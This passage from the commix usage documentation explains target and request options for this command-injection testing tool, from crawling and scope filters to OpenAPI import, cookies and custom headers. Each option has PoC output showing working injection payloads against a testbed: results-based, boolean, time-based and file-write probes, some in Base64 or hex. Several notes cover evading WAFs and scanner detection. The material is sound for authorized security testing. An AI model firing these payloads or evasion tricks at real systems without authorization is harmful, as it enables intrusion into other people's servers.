```bash
python commix.py -r request.txt
```

**PoC (`request.txt` holding a raw `GET
/scenarios/regular/GET/classic.php?addr=127.0.0.1 HTTP/1.1` request with a `Host` header):** the
request is parsed back into a target and tested exactly as `--url` would:

```text
[08:10:27] [info] Parsing HTTP request using the 'request.txt' file.
[08:10:37] [info] GET parameter 'addr' appears to be injectable via results-based classic command injection technique.
```

> [!NOTE]
> - The body is sent as the file holds it: its own line endings, and for JSON its own layout.

### Crawl website starting from target URL
Option: `--crawl=CRAWLDEPTH`

This option automatically crawls the target website starting from the specified URL to discover additional URLs for testing. The crawling depth controls how many link levels the spider follows (default is `1`). It is useful for uncovering hidden or dynamically generated URLs that may be vulnerable to command injection.

> [!NOTE]
> - Higher crawl depths can significantly increase scan duration and server load.
> - Use option `--crawl-exclude` to optimize crawling and avoid irrelevant pages.
> - Each depth follows the links found at the one before: `--crawl=2` reaches the pages linked from the pages the target URL links to.
> - Only links and form actions on the target's own host are followed; a link's escapes (`%26`, `%2F`) are kept as written.
> - The target URL is requested once; its links are read from that answer.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --crawl=2
```

**PoC:** the crawl works outward one depth at a time,
reporting how many links it found and visited at each:

```text
[08:05:50] [info] Searching for usable links with depth 1.
[08:05:50] [info] 78/78 links visited.
[08:05:51] [info] Searching for usable links with depth 2.
[08:05:51] [info] 15/15 links visited.
```

### Exclude pages from website crawling
Option: `--crawl-exclude=REGEX`

This option lets you exclude pages from crawling by specifying a regular expression. For example, to skip all pages containing the keyword `logout` in their paths, you can use `--crawl-exclude=logout`. This helps focus the scan on relevant areas and avoid undesired URLs.

```bash
python commix.py --url="http://commix-testbed/" --crawl=2 --crawl-exclude="GET"
```

> [!NOTE]
> - This option requires `--crawl` to also be given; on its own it is refused with "The
>   '--crawl-exclude' option requires usage of the '--crawl' option."
> - It applies to form actions (`--forms`), to endpoints mined from scripts (`--mine-endpoints`) and to the addresses a sitemap lists, as it does to links.

**PoC:** excluding paths matching `GET` drops every link
under `/scenarios/regular/GET/` from the crawl, cutting the depth-1 total from the 78 seen without
the switch down to 56:

```text
[08:10:37] [info] Searching for usable links with depth 1.
[08:10:38] [info] 56/56 links visited.
```

### Read the result from a second-order page
Option: `--second-url=URL`

A target that stores what it is given and runs it somewhere else - a queue, a log viewer, an admin page - answers the injected request with nothing at all. This option names the page where the result shows up, so that the answer is looked for there instead of in the response to the payload.

> [!NOTE]
> - The page is fetched after every payload, so the run costs roughly twice the requests it otherwise would.
> - Where the second-order page needs more than a plain `GET` - a method, headers or a body of its own - use `--second-req` instead.

```bash
python commix.py \
  --url="http://commix-testbed/scenarios/stateful/second_order.php" \
  --data="addr=127.0.0.1" \
  --second-url="http://commix-testbed/scenarios/stateful/second_order_log.php"
```

### Load the second-order request from a file
Option: `--second-req=FILE`

This option does what `--second-url` does, for a second-order page that cannot be reached with a plain `GET`. The file holds a raw HTTP request - method, headers and body - of the kind a proxy writes out, and that request is the one sent to read the result.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --second-req="/tmp/second.txt"
```

### Filter targets by scope
Option: `--scope=REGEX`

This option restricts testing to the targets whose URL matches a given regular expression, which is applied case-insensitively. It is useful whenever a run produces more targets than intended - a proxy log spanning every host that was browsed, a bulk file, a piped list of targets, or a crawl - and only some of them are within the engagement's scope. Targets left out are reported once, before testing begins.

The filter applies to targets parsed with `-l` and `-r`, to those provided with `-m` or through piped `stdin`, and to those discovered while crawling. A target given directly with `-u` is always tested, since it was named explicitly.

```bash
python commix.py -l burp.log --scope="(www)?\.target\.(com|net|org)"
```

**PoC (reusing the two-target `proxy.log` from `-l`
above with `--scope="localhost"`):** the run goes straight from parsing to testing a single target,
skipping the out-of-scope host without a further prompt about it:

```text
[08:09:56] [info] Using regular expression 'localhost' for filtering targets.
[08:09:56] [info] Parsing target using the 'proxy.log' file.
[08:10:05] [info] GET parameter 'addr' appears to be injectable via results-based classic command injection technique.
```

### Test HTML forms

Switch: `--forms`

This option parses HTML forms found during crawling and tests their input fields for command injection. It requires the `--crawl` option to discover and test forms on the target website.

```bash
python commix.py --url="http://commix-testbed/" --crawl=2 --forms
```

**PoC:** the crawl's forms are counted, and the first one
found - the `classic.php` scenario's own `addr` field - is confirmed injectable through it:

```text
[08:05:53] [info] Found a total of 21 targets and 34 forms.
[1/34] FORM - POST http://localhost:8081/scenarios/regular/POST/classic.php - addr=
[08:05:54] [info] POST parameter 'addr' appears to be injectable via results-based classic command injection technique.
```

### Scan URLs from `sitemap.xml` 
Option: `-x SITEMAP_URL`

This option allows commix to efficiently gather all URLs listed in the `sitemap.xml` file for scanning. This often provides comprehensive coverage of the entire application structure, improving the chances of identifying vulnerabilities across all accessible endpoints.

```bash
python commix.py -x http://www.target.com/sitemap.xml
```

> [!NOTE]
> - Only the addresses on the sitemap's own host are kept, and `--scope` applies to them as it does to crawled links; a nested sitemap on another host is not followed. An address is read with its XML escapes decoded (`&amp;` as `&`), and the sitemap is requested once.
> - With `--crawl`, `sitemap.xml` is looked for at the site's root, and what it lists is tested along with what the crawl finds.
> - The address given to `-x` is read as given, whatever it ends in; an entry the sitemap comments out is not tested.

### Derive targets from an OpenAPI (Swagger) description
Option: `--openapi=OPENAPIFILE`

Crawling finds what a site links to, and an API links to nothing: its endpoints are reached by clients that were told about them. Increasingly what tells them is a machine-readable description the service publishes itself, and that description is the whole testable surface written down - every path, the method each answers to, the parameters each takes and the shape of every request body.

This option reads such a description, from a local file or a URL, and derives one concrete request per operation. Each parameter and body is filled from the examples and types the document gives, so the request is one the target will accept far enough to run what it is given. A path parameter, a header and a cookie each carry the custom injection marker, since that is where a described API puts the values it acts on.

Both OpenAPI v3 and Swagger v2 are read, in JSON or - where the optional `pyyaml` module is available - in YAML.

```bash
python commix.py --openapi="http://commix-testbed/scenarios/discovery/openapi.json"
```

> [!NOTE]
> - An operation that cannot be built into a request is skipped with a word about why, so a partial or loose description still yields what it can.
> - Operations answering to a method that changes state (`POST`, `PUT`, `PATCH`, `DELETE`) are counted and reported before the scan starts, because testing them may create, alter or remove data on the target.
> - A description that declares authentication is pointed out when nothing was given to authenticate with, since every request would otherwise be refused.
> - The description is fetched the way the run sends its requests: through `--proxy` (or Tor), with its TLS handling, `--cookie`, `-H` headers and credentials, and with the `User-Agent` `--random-agent` or `--mobile` settles (kept for the first target). Through an HTTP proxy, an HTTPS description is asked for under its own host name. A redirect is followed the same way, through the proxy again; one leading to another host is sent there without the cookie, the credentials and any token-like header. The request is recorded in the `--har` file; it is not counted among the scan's requests.
> - A Swagger 2 description without `schemes` is targeted over the scheme it was fetched with (`https` where that is not known, as for a local file). `--scope` selects among the operations.

### Set the base URL of a host-less description
Option: `--openapi-base=OPENAPIBASE`

A description fetched by URL resolves its relative `servers` entries against the address it came from. One read from a local file has no such address, so a description that names no host of its own yields no absolute target. This option supplies that base.

```bash
python commix.py --openapi="/tmp/openapi.json" --openapi-base="http://commix-testbed"
```

### Restrict extraction to tagged operations
Option: `--openapi-tags=OPENAPITAGS`

A large description can name thousands of operations, and scanning all of them is rarely what is wanted. OpenAPI groups operations by tag, and this option keeps only those carrying at least one of the tags given.

```bash
python commix.py --openapi="http://commix-testbed/scenarios/discovery/openapi.json" --openapi-tags="lookup"
```

### Force HTTP method usage
Option: `--method=METHOD`

By default, commix attempts to determine and use the most appropriate HTTP method for interacting with the target (typically `GET` or `POST`). However, some applications may require or behave differently with other methods such as `PUT`, `DELETE`, `PATCH`, or even less common ones like `OPTIONS` or `HEAD`. This option allows you to override the default behavior and explicitly set the HTTP method commix should use in its requests. This can be essential for testing non-standard endpoints, RESTful APIs, or custom HTTP behavior that depends on specific verbs. 

It can be useful when:
- The endpoint accepts input only via a specific method not auto-selected by commix.
- You want to test whether different methods are treated inconsistently or introduce vulnerabilities (e.g., `PUT` vs `POST`).

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/PUT/classic.php" --data="addr=127.0.0.1" --method="PUT"
```

**PoC:** the parameter is set and tested as a `PUT`
parameter throughout, not a `POST` one:

```text
[08:05:29] [info] Setting PUT parameter 'addr' for tests.
[08:05:29] [info] PUT parameter 'addr' appears to be injectable via results-based classic command injection technique.
```

---

# Request options

These options configure the details of the HTTP request sent to the target, such as custom headers, cookies, authentication credentials, timeouts, proxy usage, and user agent strings. They enable tailoring the request to bypass security controls or fit specific scenarios.

### HTTP data
Option: `-d DATA,` `--data=DATA`

By default, commix uses the HTTP `GET` method to send requests. However, if you provide data using the `--data` option (which includes key-value pairs meant for the request body), commix automatically switches to using the `POST` method. This allows it to simulate form submissions or API interactions that rely on request bodies. 

It can be useful for:
- Sending the request as `POST` instead of `GET`, which may be necessary when targeting endpoints that only accept or process input through the request body. This approach also helps bypass certain server-side filters or access control rules that apply differently to `GET` and `POST` methods.
- Testing parameters from both the query string (`URL`) and the `POST` body for command injection vulnerabilities, ensuring that all possible entry points are evaluated.

> [!NOTE]
> - You can override the method explicitly using `--method` (if needed).
> - This approach is useful for testing forms, and APIs that expect `POST`ed data.
> - `JSON` and `XML` bodies are recognized whatever their shape, including a body holding a single parameter or a nested one, and are sent with the layout they were given: indentation, the spacing around separators and the whitespace between tags are all kept as provided. A value is sent as it was written, a comma or a space inside a string included.
> - A key that appears more than once in `JSON` data is reported, since only its last occurrence survives parsing.
> - Every value of a `JSON` body is tested on its own - each member of an object and each element of an array, at any depth - and is reported under its path: `user.host`, `hosts[1]`, or `[1].addr` for an element of a body that is itself an array. An empty value is tested as well, unless `--skip-empty` is given, and so is an empty `XML` element.
> - An asterisk (`*`) inside a `JSON` value, a nested one or an array element included, marks that field alone for testing, and the requests sent carry the payload without the asterisk.
> - Any other body - form data, a raw body or a `GraphQL` document - is sent as written as well, every space in its names and values kept.
> - A single form field left out of testing - an anti-CSRF token, an empty value under `--skip-empty`, or a field unmarked while a `*` marks another place - is sent as given and is not itself tested as a parameter.
> - A `GraphQL` document is recognized as well, whether it arrives on its own or inside the `JSON` envelope a client sends. What is tested is the argument inside the document rather than the document around it: a payload appended to the whole query lands past its last brace and only makes it invalid. The argument's own value is what goes in front of the payload. A document whose arguments carry no string (e.g. `ping(count: 4)`) has no such place, and the payload follows the document. A document sent on its own is given the `application/graphql` content type.
> - Where a client passes its argument in `variables` instead of writing it into the query, that value is an ordinary `JSON` member and is tested as one - reported under the path it sits at, such as `variables.host`.
> - A `multipart/form-data` body is recognized by its parts, and its text fields are tested one by one, each reported under its own name; a part carrying a file (`filename=`) or a nested multipart body is sent as it is and never tested. Where no `Content-Type` is given, the body is sent as `multipart/form-data` with the boundary it is written with, from the first request on - a target that refuses any other type is reached by the connection checks too. An asterisk (`*`) inside a field's value marks that field alone for testing.
> - A `JSON`, `XML`, `GraphQL` or `multipart/form-data` body that commix is told not to process (answering `n` when asked) is read as plain data, the way a form is: it is sent as written, cut only at `&` (or at the `--param-del` character), and a piece holding `=` is tested under the name in front of its first `=`, with everything after it, line breaks included, as its value. The question is asked once per target. The run goes on with the URL's parameters as well; it stops with "No parameter(s) found" only when there is nothing else to test.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/POST/classic.php" --data="addr=127.0.0.1&name=test"
```

**PoC:** the method switches to `POST` and the `addr`
field of the body is confirmed injectable:

```text
[08:05:39] [info] Setting POST parameter 'addr' for tests.
[08:05:39] [info] POST parameter 'addr' appears to be injectable via results-based classic command injection technique.
```

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/POST/classic_graphql.php" --data='query { ping(host: "127.0.0.1") }'
```

> [!NOTE]
> - XML attribute values are tested as parameters of their own, named `element@attribute` (namespace declarations are not); `-p` and `--skip` name one either way (`-p addr@id` or `-p id`). While one element or attribute is tested, every other element keeps its attributes as given. In JSON, GraphQL, XML and multipart values, the text around a `*` marker reaches the target once, on its own side of the payload.

### `Host` HTTP header
Option: `--host=HOST`

This option is useful when testing virtual hosts or servers that rely on the `Host` header for routing requests. Setting a custom `Host` header helps target specific sites hosted on the same IP address or server.

> [!NOTE]
> - By default `Host` HTTP header is parsed from a provided target URL. With several targets (`-m`, a crawl, a sitemap)
>   it is taken from each target's own address rather than carried over from the first; a value given with `--host`
>   is used for all of them.
> - The `Host` HTTP header is tested if the `--level` is set to `3`.
> - Placing the `*` injection marker in the value tests this header on its own, whatever the
>   `--level` is, and leaves the other headers alone.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/POST/classic.php" --data="addr=127.0.0.1" --host="example.local"
```

**PoC:** every request carries the given value instead of
the target's own host, and the injection point is still found normally since `--level` was left at
its default (the header itself is not what is being tested here):

```text
Host: example.local
[08:22:20] [info] POST parameter 'addr' appears to be injectable via results-based classic command injection technique.
```

### `Referer` HTTP header
Option: `--referer=REFERER`

This option sets a custom `Referer` HTTP header to simulate requests originating from a specific page or domain. It can be useful for testing how the target handles requests based on their referral source or to bypass certain access restrictions.

> [!NOTE]
> - The `Referer` HTTP header is tested if the `--level` is set to `3`.
> - Where it is set from the target's address (at `--level=3`), a list of targets takes it from each target's own address; a value given with `--referer` is used for all of them.
> - Placing the `*` injection marker in the value tests this header on its own, whatever the
>   `--level` is, and leaves the other headers alone.

```bash
python commix.py --url="http://commix-testbed/scenarios/referer/referer(classic).php" --referer="https://google.com" --level=3 -p referer
```

**PoC:** at `--level=3` the header itself is set for
testing and confirmed injectable via all four techniques (`-p referer` keeps the run scoped to just
this header - without it, `--level=3` sweeps every testable header and parameter, which costs far
more requests):

```text
Identified the following injection point(s) with a total of 207 HTTP(S) requests:
Parameter: referer (HTTP Header)
 * Technique: Results-based
 * Type: Classic command injection
 * Payload: https://google.com';echo NNUYKP$((31+93))$(echo NNUYKP)NNUYKP;'

 * Technique: Boolean-based
 * Type: Blind command injection
 * Payload: https://google.com'\nZYPV=$(echo CKPGIW)\n[ ${#ZYPV} -eq 6 ]\n'

 * Technique: Time-based
 * Type: Blind command injection
 * Payload: https://google.com';ZYPV=$(echo EYRSHP);ZYPV1=${#ZYPV};sleep $((5*(6==$ZYPV1)));'

 * Technique: File-based
 * Type: Blind command injection
 * Payload: https://google.com';echo FAYCXX >/var/www/commix-testbed.com/public_html/FAYCXX.txt;'
```

### `User-Agent` HTTP header
Option: `--user-agent`

This option specifies a custom User-Agent string to mimic different browsers, devices, or clients. It helps test how the target responds to various user agents and can be used to bypass User-Agent-based filters or restrictions.

By default, commix performs HTTP requests with the following `User-Agent` HTTP header value:
```
commix/vX.Y.devZZ (https://commixproject.com)
```

> [!NOTE]
> - The `User-Agent` HTTP header is tested if the `--level` is set to `3`.
> - Placing the `*` injection marker in the value tests this header on its own, whatever the
>   `--level` is, and leaves the other headers alone.

```bash
python commix.py --url="http://commix-testbed/scenarios/user-agent/ua(classic).php" --user-agent="Mozilla/5.0" --level=3 -p user-agent
```

**PoC:** the header is set for testing and confirmed
injectable via all four techniques, the given value carried into each payload (`-p user-agent` keeps
the run scoped to just this header):

```text
Identified the following injection point(s) with a total of 207 HTTP(S) requests:
Parameter: user-agent (HTTP Header)
 * Technique: Results-based
 * Type: Classic command injection
 * Payload: Mozilla/5.0';echo ZBUNJZ$((19+83))$(echo ZBUNJZ)ZBUNJZ;'

 * Technique: Boolean-based
 * Type: Blind command injection
 * Payload: Mozilla/5.0'\nLVZO=$(echo GTSAAF)\n[ ${#LVZO} -eq 6 ]\n'

 * Technique: Time-based
 * Type: Blind command injection
 * Payload: Mozilla/5.0';LVZO=$(echo VVZFBG);LVZO1=${#LVZO};sleep $((5*(6==$LVZO1)));'

 * Technique: File-based
 * Type: Blind command injection
 * Payload: Mozilla/5.0';echo BFDUHA >/var/www/commix-testbed.com/public_html/BFDUHA.txt;'
```

> [!NOTE]
> - A header value carrying more than one `*` marker is tested once per marker, the places named after the header (e.g. `user-agent#2`, selectable with `-p user-agent#2`). A value that cannot be sent as Latin-1 (e.g. from a tamper script) goes out as UTF-8.

### Use random `User-Agent` HTTP header
Switch: `--random-agent`

This option instructs commix to use a randomly selected `User-Agent` header from a built-in list of common browser and device signatures. 

It helps evade basic security mechanisms and filtering rules that:
- Block or throttle requests based on known scanner `User-Agent`s
- Apply stricter rules to suspected automated tools
- Serve different content or behavior depending on the perceived client

> [!NOTE]
> - The headers that go with a browser's `User-Agent` follow it: `Accept` is sent as a browser sends it, and an `Accept-Language` is added, in place of the catch-all `*/*` and the silence a scanner is recognised by. A browser's `User-Agent` over a scanner's `Accept` still reads as a scanner to anything weighing the headers as a set.
> - Can be combined with `--header` or `--headers` for further customization of HTTP headers.
> - Useful in stealth assessments or when bypassing naive WAFs and CDN edge filters.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --random-agent
```

**PoC:** the fetched value is announced once, then used
as the `User-Agent` on every request of the run:

```text
[08:31:28] [info] The fetched random HTTP User-Agent header value is 'Mozilla/5.0 (X11; CrOS x86_64 14541.0.0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'.
```

### Imitate a smartphone 
Switch: `--mobile`

This option sets the HTTP `User-Agent` header to mimic a smartphone or mobile device. It is useful for targeting mobile-specific application interfaces, content, or security behaviors that differ from desktop views. Some applications apply different validation or filtering rules to mobile clients, making this option essential when attempting to bypass device-specific protections or access mobile-only endpoints.

```bash  
python commix.py --url="http://commix-testbed/scenarios/stateful/mobile.php?addr=127.0.0.1" --mobile
```

**PoC:** the scenario only runs the command on its mobile
branch (a desktop `User-Agent` just gets the value echoed back, unexecuted); every request goes out
with a phone `User-Agent` instead of commix's own, and the mobile branch is caught as injectable:

```text
GET /scenarios/stateful/mobile.php?addr=127.0.0.1&YITK=... HTTP/1.1
User-Agent: Mozilla/5.0 (iPhone; CPU iPhone OS 18_7 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.7 Mobile/15E148 Safari/604.1
[info] GET parameter 'addr' appears to be injectable via file-based blind command injection technique.
```

### Set parameters splitting character
Option: `--param-del=PDEL`

This option lets you specify a custom delimiter character to split multiple parameters in HTTP requests. By default, commix expects parameters to be separated by the ampersand (`&`) character, which is standard in URL query strings and `POST` bodies. However, some applications or legacy systems may use alternative delimiters like semicolon (`;`) or others. Using this option ensures that commix correctly parses each parameter individually, allowing accurate injection testing on all supplied parameters regardless of the separator used.

```bash
python commix.py --url="http://commix-testbed/scenarios/stateful/param_del.php?addr=127.0.0.1;count=1" --param-del=";"
```

**PoC:** this scenario parses `QUERY_STRING` by hand, on
`;` rather than `&`, so the query string has to be split the same way for `addr` to be tested on its
own rather than as one blob with the whole string in it. With `--param-del=";"` given, `addr` is
picked up and confirmed injectable via all four techniques:

```text
Identified the following injection point(s) with a total of 63 HTTP(S) requests:
Parameter: addr (GET)
 * Technique: Results-based
 * Type: Classic command injection
 * Payload: 127.0.0.1;echo GWPKWP$((65+98))$(echo GWPKWP)GWPKWP;
```

> [!NOTE]
> - The character splits the query and the POST data alike, wherever it appears.

### Set the encoding a parameter's value is carried in
Option: `--param-encoding=ENCODING`

Some applications carry a parameter's value written in something rather than as it stands - Base64 in an identifier, hex in a token - and decode it before the value reaches whatever runs it. This option says so, naming the encoding for the parameters that use one, or one encoding for every parameter tested. The value is read back as what it stands for, the payload goes into that, and the whole value is written out again the way it arrived - alphabet, padding and all - so what the target receives is a value it recognises.

> [!NOTE]
> - The encodings are `base64`, `base64-safe` (the URL and filename alphabet of RFC 4648, written without padding), `hex` and `jwt-kid`.
> - `jwt-kid` is for a parameter carrying a JSON Web Token: what it stands for is the token's `kid` field, and writing it out again rebuilds the token around the new value with its claims and signature left exactly as they arrived. [`--jwt`](https://github.com/commixproject/commix/wiki/Usage#audit-the-requests-json-web-token) sets this up on its own where it finds a token that names one, so it rarely has to be asked for by hand.
> - Where nothing is named, a value that is written in one of these is recognised on its own and you are asked whether to keep it that way.
> - A value that does not decode as the named encoding ends the run rather than being sent as something the target cannot read.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic_b64.php?addr=MTI3LjAuMC4x" --param-encoding="addr=base64"
```

**PoC:** the payload is decoded into, injected as, and
re-encoded back into Base64 before it is sent. Left unrestricted, results-based, boolean-based and
file-based all confirm. Time-based does not settle on this host: the base64-encoded delay payload's
timing reads as unstable, and in `--batch` mode the default answer to "continue with a longer delay"
is yes, so the run spends several minutes bumping the delay before quietly dropping the technique
rather than skipping it outright - expect the run to take noticeably longer than the other examples
on this page:

```text
Identified the following injection point(s) with a total of 125 HTTP(S) requests:
Parameter: addr (GET)
 * Technique: Results-based
 * Type: Classic command injection
 * Payload: MTI3LjAuMC4xO2VjaG8gV1dWWklaJCgoODUrOTgpKSQoZWNobyBXV1ZaSVopV1dWWklaOw==

 * Technique: Boolean-based
 * Type: Blind command injection
 * Payload: MTI3LjAuMC4xJiZNV0k9IiQoZWNobyBPTldKV1ApIiYmWyAkeyNNV0l9IC1lcSA2IF0mJjo=

 * Technique: File-based
 * Type: Blind command injection
 * Payload: MTI3LjAuMC4xJiZlY2hvIFFIWUFGSCA+L3Zhci93d3cvaHRtbC9RSFlBRkgudHh0JiY6
```

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic_hex.php?addr=3132372e302e302e31" --param-encoding=hex
```

**PoC:** the same, in hex. Left unrestricted, results-based,
boolean-based and file-based all confirm. Time-based has the same timing-noise trouble as the
Base64 example above, and the same long, request-heavy detour before it drops out of the result:

```text
Identified the following injection point(s) with a total of 131 HTTP(S) requests:
Parameter: addr (GET)
 * Technique: Results-based
 * Type: Classic command injection
 * Payload: 3132372e302e302e313b6563686f20584d5250584f24282834302b35292924286563686f20584d5250584f29584d5250584f3b

 * Technique: Boolean-based
 * Type: Blind command injection
 * Payload: 3132372e302e302e313b52494d3d2224286563686f2044445a50514329223b6966205b20247b2352494d7d202d65712036205d3b7468656e206563686f2055474e524e4f3b66693b

 * Technique: File-based
 * Type: Blind command injection
 * Payload: 3132372e302e302e313b6563686f20424754574145203e2f7661722f7777772f68746d6c2f4247545741452e7478743b
```

### Set custom `Cookie` header values
Option: `--cookie=COOKIE`

This option sets one or more custom cookie values to be included in the `Cookie` header of each request. It is particularly useful for maintaining authenticated sessions, simulating specific user roles or states, or reproducing application behavior under specific conditions. This allows commix to access and test parts of the application that are otherwise restricted to logged-in or session-specific users.

> [!NOTE]
> - The cookie string should follow the standard format: `key1=value1; key2=value2`.
> - Cookies the server sets are sent on with the following requests, after asking once whether to use them; one it sets again with a new value is sent with that value from then on. This includes a cookie set by a redirect, which goes on with the request the redirect asks for - a login that hands out its session on a `302` is followed with that session. A redirect to another host carries no cookie.
> - A cookie given here is kept as given when the server sends another value for it, unless the answer to the question about it is yes (with `--batch`, it is kept). A cookie that is being tested - with `--level=2` or higher, named with `-p`, or carrying the `*` marker - is never replaced by the server's value. [`--drop-set-cookie`](https://github.com/commixproject/commix/wiki/Usage#ignore-set-cookie-headers) ignores what the server sets altogether.

```bash
python commix.py --url="http://commix-testbed/scenarios/cookie/cookie(classic).php" --cookie="addr=127.0.0.1" --level=2
```

**PoC:** the `addr` cookie is set for testing and
confirmed injectable via all four techniques:

```text
Identified the following injection point(s) with a total of 53 HTTP(S) requests:
Parameter: addr (Cookie)
 * Technique: Results-based
 * Type: Classic command injection
 * Payload: 127.0.0.1;echo DNNYBR$((43+26))$(echo DNNYBR)DNNYBR;

 * Technique: Boolean-based
 * Type: Blind command injection
 * Payload: 127.0.0.1;NLZG=$(echo XIRYAB);[ ${#NLZG} -eq 6 ];

 * Technique: Time-based
 * Type: Blind command injection
 * Payload: 127.0.0.1;NLZG=$(echo QEWTAJ);NLZG1=${#NLZG};sleep $((5*(6==$NLZG1)));

 * Technique: File-based
 * Type: Blind command injection
 * Payload: 127.0.0.1;echo YJUPNQ >/var/www/html/YJUPNQ.txt;
```

> [!NOTE]
> - Payloads put in a cookie are URL-encoded after one question per target, answered `no` by default on an `.aspx` target (ASP.NET reads cookie values undecoded) and `yes` otherwise; it is not asked with `--skip-urlencode`.

### Load cookies from a file
Option: `--load-cookies=LOAD_COOKIES`

This option reads the cookies of a file written in the Netscape/wget format, the one browsers and tools such as `wget` or `curl` export, and sends the ones meant for the target: a cookie is sent only where its domain and path match the target's address, it has not expired, and, if marked secure, the target is reached over HTTPS. A file holding none for the target ends the run with "No valid cookies found". It saves copying an authenticated session into `--cookie` by hand, which is error prone for a session made of several cookies.

Lines beginning with `#` are treated as comments, apart from the `#HttpOnly_` prefix, which marks a cookie the browser keeps from scripts and says nothing about whether it should be sent.

> [!NOTE]
> - The file is read when the scan starts, and again for each target where there are several (`-m`, a crawl, `-r`, `-l`). Use `--live-cookies` for a session that is refreshed while the scan runs.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --load-cookies="cookies.txt"
```

**PoC (`/scenarios/cookie/cookie(classic).php`, `cookies.txt`
holding a single Netscape-format `addr` cookie line):** the file is read once at the start, and the
cookie it carries is picked up for testing exactly as `--cookie` would:

```text
[08:32:45] [info] Loading cookies from the 'cookies.txt' file.
[08:33:04] [info] Cookie parameter 'addr' appears to be injectable via results-based classic command injection technique.
```

### Load up-to-date cookies from a file
Option: `--live-cookies=LIVE_COOKIES`

This option reads the cookies afresh before every request, from a file that something else keeps up to date - a browser extension, or a script that logs in again when the session expires. It is what keeps a long scan alive against an application that rotates or times out its session, where a value provided once with `--cookie` would stop being accepted partway through.

The file may hold either the `Cookie` header as it would be sent, with or without the `Cookie:` prefix, or the same Netscape/wget format that `--load-cookies` reads.

> [!NOTE]
> - A file that is missing or still empty is waited for, since whatever writes it may be logging back in.
> - Where both this and `--load-cookies` are given, this one is used, as it is read again anyway.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --live-cookies="live_cookies.txt"
```

**PoC (`/scenarios/cookie/cookie(classic).php`, `live_cookies.txt`
holding a plain `addr=127.0.0.1` line):** the cookie is re-read before each request and tested the
same way:

```text
[08:33:23] [info] Cookie parameter 'addr' appears to be injectable via results-based classic command injection technique.
```

### Set cookies splitting character
Option: `--cookie-del=CDEL`

This option allows you to specify a custom delimiter character to separate multiple cookies in the `Cookie` header. By default, cookies are split using the semicolon (`;`) character. However, in certain applications or testing environments - such as those using custom parsing logic or non-standard formatting - using an alternative delimiter (e.g., `|` or `,`) may be necessary to ensure proper recognition and injection of individual cookie values.This is particularly useful when working with intercepted or reconstructed HTTP traffic that deviates from conventional formatting, or when fuzzing cookie-based injection points.

> [!NOTE]
> - It is a single character. A longer value is refused on the command line, since it would split the header somewhere nothing asked it to and leave every cookie behind the first one reported as absent. Written as an escape (e.g. `"\n"`), it counts as the one character it stands for.

```bash
python commix.py --url="http://commix-testbed/scenarios/stateful/cookie_del.php" --cookie="addr=127.0.0.1|lang=en" --cookie-del="|" --skip-urlencode --level=2
```

**PoC:** this scenario parses the `Cookie` header by hand,
on `|` rather than `;` - so `--skip-urlencode` is needed too, to let the separator itself arrive
unencoded. With both given, the two `|`-separated cookies are parsed apart correctly, and `addr` is
the one found injectable:

```text
[info] Setting Cookie parameter 'addr' for tests.
[info] Cookie parameter 'addr' appears to be injectable via results-based classic command injection technique.
```

### Force `HTTP/1.0` protocol

Switch: `--http1.0`

This option forces commix to send all outgoing requests using the legacy `HTTP/1.0` protocol instead of the default `HTTP/1.1`.

> [!NOTE]
> - Useful for interacting with legacy servers, troubleshooting protocol-specific issues, or working around situations where newer HTTP versions may be unstable or unsupported.
> - `HTTP/1.0` protocol does **not keep connections open by default**, so each request typically opens a new TCP connection. This can add extra overhead and slightly impact performance compared to `HTTP/1.1`, which reuses connections for faster communication.
> - **Warning:** Servers that require `HTTP/1.1` or `HTTP/2` may reject `HTTP/1.0` requests or behave unexpectedly.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --http1.0
```

**PoC:** every request line is sent as `HTTP/1.0`, and
Keep-Alive is turned off to match:

```text
[08:33:45] [debug] Persistent (Keep-Alive) connections were disabled (incompatible with the HTTP/1.0 protocol).
GET /scenarios/regular/GET/classic.php?addr=127.0.0.1&EIVS=... HTTP/1.0
```

### Set extra HTTP header (single)
Option: `-H HEADER`, `--header=HEADER`

This option adds a single custom HTTP header to all HTTP requests sent by commix. It is useful for scenarios where a specific header is required - such as authentication, session identification, client emulation, or routing logic. The header is included exactly as provided and must follow the standard `Header-Name: value` format. This option is designed for situations where only one extra header is needed. 

> [!NOTE]
> - To add multiple headers, use the `--headers=HEADERS` option, which supports a newline-separated list.

```bash
python commix.py --url="http://commix-testbed/scenarios/custom-header/xff(classic).php" --header="X-Forwarded-For: 127.0.0.1*"
```

**PoC:** the `*` marker puts the payload straight into
the custom header, and it comes back confirmed injectable:

```text
(custom) X-Forwarded-For HTTP Header is vulnerable. Do you want to keep testing the others (if any)? [y/N] N
Identified the following injection point(s) with a total of 140 HTTP(S) requests:
Parameter: x-forwarded-for (HTTP Header)
 * Technique: Results-based
 * Type: Classic command injection
 * Payload: 127.0.0.1;echo DVNIUO$((13+68))$(echo DVNIUO)DVNIUO;

 * Technique: Boolean-based
 * Type: Blind command injection
 * Payload: 127.0.0.1\nIFQI=$(echo WTZVDK)\n[ ${#IFQI} -eq 6 ]\n

 * Technique: Time-based
 * Type: Blind command injection
 * Payload: 127.0.0.1;IFQI=$(echo XFPOMS);IFQI1=${#IFQI};sleep $((5*(6==$IFQI1)));

 * Technique: File-based
 * Type: Blind command injection
 * Payload: 127.0.0.1;IFQI=$(echo CPXAZP >/tmp/ATPPBS.txt);IFQI=$(cat /tmp/ATPPBS.txt);IFQI1=${#IFQI};sleep $((5*(6==${IFQI1})));
```

### Set extra HTTP headers (bulk)
Option: `--headers=HEADERS`

